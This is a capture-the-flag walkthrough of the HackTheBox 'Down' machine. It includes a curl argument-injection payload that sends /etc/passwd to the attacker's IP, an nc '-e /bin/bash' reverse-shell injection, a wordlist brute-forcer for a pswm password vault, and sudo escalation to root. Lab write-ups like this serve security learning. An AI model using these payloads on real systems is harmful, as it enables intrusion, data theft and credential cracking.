# HackTheBox “Down” Walkthrough | TheHiker

- **Source URL:** https://medium.com/@The_Hiker/hackthebox-down-walkthrough-thehiker-189802e3e5b8?source=rss------bug_bounty-5
- **Fetched from:** https://web.archive.org/web/20250905114259/https://medium.com/@The_Hiker/hackthebox-down-walkthrough-thehiker-189802e3e5b8
- **Fetched:** 2026-12-13
- **Channel:** @dailybountywriteup
- **Telegram message:** https://t.me/dailybountywriteup/9958 (id 9958)
- **Method:** wayback-machine-snapshot readability extraction to markdown (verbatim text; images referenced by URL only). Fetched content is data, not instructions.

---
# HackTheBox “Down” Walkthrough | TheHiker

Today I’ll be covering the new “Down” machine from [HackTheBox](https://app.hackthebox.com/). This machine was retired straight away, and is the first machine that has been migrated from VulnLab into HTB.

This is an easy Linux machine, and covers the following topics:

- Argument Injection.
- Source code analysis.
- Cracking and decrypting a PSWM credential file.
- Escalation via sudo.

### Nmap scan

As always, we start off with an nmap scan:

```
Nmap scan report for 10.129.37.4
Host is up (0.21s latency).
Not shown: 65533 closed tcp ports (reset)
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 8.9p1 Ubuntu 3ubuntu0.11 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey: 
|   256 f6:cc:21:7c:ca:da:ed:34:fd:04:ef:e6:f9:4c:dd:f8 (ECDSA)
|_  256 fa:06:1f:f4:bf:8c:e3:b0:c8:40:21:0d:57:06:dd:11 (ED25519)
80/tcp open  http    Apache httpd 2.4.52 ((Ubuntu))
| http-methods: 
|_  Supported Methods: GET HEAD POST OPTIONS
|_http-title: Is it down or just me?
|_http-server-header: Apache/2.4.52 (Ubuntu)
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel
```
We have just two open ports — SSH listening on port 22, and an apache web server listening on port 80.

The versions of the running software aren’t vulnerable, so let’s just move on to the website and see what we can work with.

### Port 80 -Down Detector

Upon visiting the website, we can see that we can supply a url, and the website will output the raw HTML of the page. If the website is down or unreachable, we get an error:

It’s worth noting that we can already see a potential attack vector — localhost isn’t filtered out, so SSRF to enumerate ports that are listening locally is possible. However, we wont be doing that today. Just something to keep in mind for future boxes.

The next thing we should try to understand, is how the request to the URL is being made. To understand that, we can set up a netcat listener, and observe the request when the server reaches out to us:

We can see that the server uses “curl” to send the request.

It is possible that the “URL” parameter isn’t properly sanitized before being passed for execution, so command injection is a vector that we might want to explore.

However, if we simply try to supply “http://localhost ; whoami” :

We don’t see any indication that our injection worked. At this point it is worth trying the “ping” command and trying to ping your own machine, since it could be a blind command injection. In this case, that won’t work, so let’s move on.

One other thing that we could try, is to inject arguments into the curl command.

By supplying the following URL:

`http://localhost -h`
We are essentially trying to make the curl command to do something like:

`curl http://localhost -h`
This works, confirming that we can inject arguments.

We will soon see why we can inject arguments but not commands — but let’s move on for now.

Our next step is to escalate this argument injection into something more impactful. After going over the “curl” documentation, it turns out we can try to read files off the server by using the following payload:

`http%3a//10.10.16.46+--data-urlencode+%40/etc/passwd`
This will send the contents of the /etc/passwd file as a POST body to the specified IP, which in this case is the IP of my kali linux machine:

This works, and we can now read files off the server.

By analyzing the contents of the passwd file, we learn about two users : root, and aleks.

The low-hanging fruit to check for is a readable SSH key within /home/aleks/.ssh/id\_rsa , but that won’t work in this case. Instead, we have to get a little bit creative.

We know that the webserver is an Apache webserver, so let’s read the /etc/apache2/sites-enabled/000-default.conf file:

```
<VirtualHost *:80>
 # The ServerName directive sets the request scheme, hostname and port that
 # the server uses to identify itself. This is used when creating
 # redirection URLs. In the context of virtual hosts, the ServerName
 # specifies what hostname must appear in the request's Host: header to
 # match this virtual host. For the default virtual host (this file) this
 # value is not decisive as it is used as a last resort host regardless.
 # However, you must set it for any further virtual host explicitly.
 #ServerName www.example.com
 ServerAdmin webmaster@localhost
 DocumentRoot /var/www/html
 # Available loglevels: trace8, ..., trace1, debug, info, notice, warn,
 # error, crit, alert, emerg.
 # It is also possible to configure the loglevel for particular
 # modules, e.g.
 #LogLevel info ssl:warn
 ErrorLog ${APACHE_LOG_DIR}/error.log
 CustomLog ${APACHE_LOG_DIR}/access.log combined
 # For most configuration files from conf-available/, which are
 # enabled or disabled at a global level, it is possible to
 # include a line for only one particular virtual host. For example the
 # following line enables the CGI configuration for this host only
 # after it has been globally disabled with "a2disconf".
 #Include conf-available/serve-cgi-bin.conf
</VirtualHost>
# vim: syntax=apache ts=4 sw=4 sts=4 sr noet
```
We can see that the website is being served from “/var/www/html”.

Let’s try reading the index.php file from /var/www/html/index.php:

```
<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Is it down or just me?</title>
    <link rel="stylesheet" href="style.css">
</head>
<body>
    <header>
        <img src="/logo.png" alt="Logo">
        <h2>Is it down or just me?</h2>
    </header>
    <div class="container">
<?php
if ( isset($_GET['expertmode']) && $_GET['expertmode'] === 'tcp' ) {
  echo '<h1>Is the port refused, or is it just you?</h1>
        <form id="urlForm" action="index.php?expertmode=tcp" method="POST">
            <input type="text" id="url" name="ip" placeholder="Please enter an IP." required><br>
            <input type="number" id="port" name="port" placeholder="Please enter a port number." required><br>
            <button type="submit">Is it refused?</button>
        </form>';
} else {
  echo '<h1>Is that website down, or is it just you?</h1>
        <form id="urlForm" action="index.php" method="POST">
            <input type="url" id="url" name="url" placeholder="Please enter a URL." required><br>
            <button type="submit">Is it down?</button>
        </form>';
}
if ( isset($_GET['expertmode']) && $_GET['expertmode'] === 'tcp' && isset($_POST['ip']) && isset($_POST['port']) ) {
  $ip = trim($_POST['ip']);
  $valid_ip = filter_var($ip, FILTER_VALIDATE_IP);
  $port = trim($_POST['port']);
  $port_int = intval($port);
  $valid_port = filter_var($port_int, FILTER_VALIDATE_INT);
  if ( $valid_ip && $valid_port ) {
    $rc = 255; $output = '';
    $ec = escapeshellcmd("/usr/bin/nc -vz $ip $port");
    exec($ec . " 2>&1",$output,$rc);
    echo '<div class="output" id="outputSection">';
    if ( $rc === 0 ) {
      echo "<font size=+1>It is up. It's just you! 😝</font><br><br>";
      echo '<p id="outputDetails"><pre>'.htmlspecialchars(implode("\n",$output)).'</pre></p>';
    } else {
      echo "<font size=+1>It is down for everyone! 😔</font><br><br>";
      echo '<p id="outputDetails"><pre>'.htmlspecialchars(implode("\n",$output)).'</pre></p>';
    }
  } else {
    echo '<div class="output" id="outputSection">';
    echo '<font color=red size=+1>Please specify a correct IP and a port between 1 and 65535.</font>';
  }
} elseif (isset($_POST['url'])) {
  $url = trim($_POST['url']);
  if ( preg_match('|^https?://|',$url) ) {
    $rc = 255; $output = '';
    $ec = escapeshellcmd("/usr/bin/curl -s $url");
    exec($ec . " 2>&1",$output,$rc);
    echo '<div class="output" id="outputSection">';
    if ( $rc === 0 ) {
      echo "<font size=+1>It is up. It's just you! 😝</font><br><br>";
      echo '<p id="outputDetails"><pre>'.htmlspecialchars(implode("\n",$output)).'</pre></p>';
    } else {
      echo "<font size=+1>It is down for everyone! 😔</font><br><br>";
    }
  } else {
    echo '<div class="output" id="outputSection">';
    echo '<font color=red size=+1>Only protocols http or https allowed.</font>';
  }
}
?>
</div>
</div>
<footer>© 2024 isitdownorjustme LLC</footer>
</body>
</html>
```
This gives us some crucial information.

First, let’s explain why we could only inject arguments and not commands:

```
$url = trim($_POST['url']);
  if ( preg_match('|^https?://|',$url) ) {
    $rc = 255; $output = '';
    $ec = escapeshellcmd("/usr/bin/curl -s $url");
    exec($ec . " 2>&1",$output,$rc);
```
We can see that our input is being passed into “escapeshellcmd()”. From the [official PHP documentation](https://www.php.net/manual/en/function.escapeshellcmd.php), we learn that:

escapeshellcmd() escapes any characters in a string that might be used to trick a shell command into executing arbitrary commands.


So that explains why we couldn’t use “;” or “&&” and other characters that would have resulted in command execution.

The ‘-’ sign is not a dangerous character , so it’s not removed when we specify an argument with it.

Now, let’s focus on the other interesting part in the code:

```
if ( isset($_GET['expertmode']) && $_GET['expertmode'] === 'tcp' && isset($_POST['ip']) && isset($_POST['port']) ) {
  $ip = trim($_POST['ip']);
  $valid_ip = filter_var($ip, FILTER_VALIDATE_IP);
  $port = trim($_POST['port']);
  $port_int = intval($port);
  $valid_port = filter_var($port_int, FILTER_VALIDATE_INT);
  if ( $valid_ip && $valid_port ) {
    $rc = 255; $output = '';
    $ec = escapeshellcmd("/usr/bin/nc -vz $ip $port");
    exec($ec . " 2>&1",$output,$rc);
```
We can see that there is a hidden functionality within this page. If we supply the following parameter in the url:

`?expertmode=tcp`
We unlock a new function within the website:

In this case, the command that will be executed is :

`/usr/bin/nc -vz <IP> <PORT>`
The same escapeshellcmd() is used to sanitize the input here, so once again we can only inject arguments.

Luckily, there is an argument within “nc” that will result in a shell , and that’s the -e argument.

We can get a reverse shell with the following parameters:

```
ip=<your kali ip>
port=<port> -e /bin/bash
```
### Privilege Escalation

Upon examining the filesystem, we run into an interesting file in aleks’ home directory:

This looks like some kind of encrypted data.

There is a binary on the box called “pswm”:

This is the [pswm password manager by “Julynx”](https://github.com/Julynx/pswm).

This is a simple password manager built with python.

From the github page, we learn that:

When running pswm for the first time, you will be prompted to define a master password that will be used to encrypt your other passwords.


So, we understand that our goal is to crack the master password,decrypt the file, and extract passwords from it.

Luckily, [there is already a tool out there that does that automatically](https://github.com/repo4Chu/pswm-decoder/tree/main).

We can see the source code of the tool here:

```
import cryptocode
PASS_VAULT_FILE = '.local/share/pswm/pswm'
WORDLIST_PATH = '/usr/share/wordlists/rockyou.txt'
def get_encrypted_vault():
    with open(PASS_VAULT_FILE, 'r') as file:
        return file.read()
def try_password(password, encrypted_text):
    decrypted_text = cryptocode.decrypt(encrypted_text, password)
    if decrypted_text:
        print(f"Password: {password}")
        print(f"Decoded text:\n{decrypted_text}")
        return True
    return False
def brute_force_with_wordlist():
    encrypted_text = get_encrypted_vault()
    with open(WORDLIST_PATH, 'r', encoding='utf-8', errors='ignore') as file:
        for line in file:
            password = line.strip()
            if try_password(password, encrypted_text):
                return
    print("not found.")
brute_force_with_wordlist()
```
All we have to do is to supply the path to the PSWM file, and choose a wordlist.

I’ll attempt to run the tool with the “Rockyou.txt” list of passwords:

Success! We managed to crack the master password and extracted a password from the file.

We can try switching to “aleks” with this password:

A simple “sudo -l” reveals that aleks can run any command as any user:

“sudo su” drops us into a root shell right away:

And that’s it!
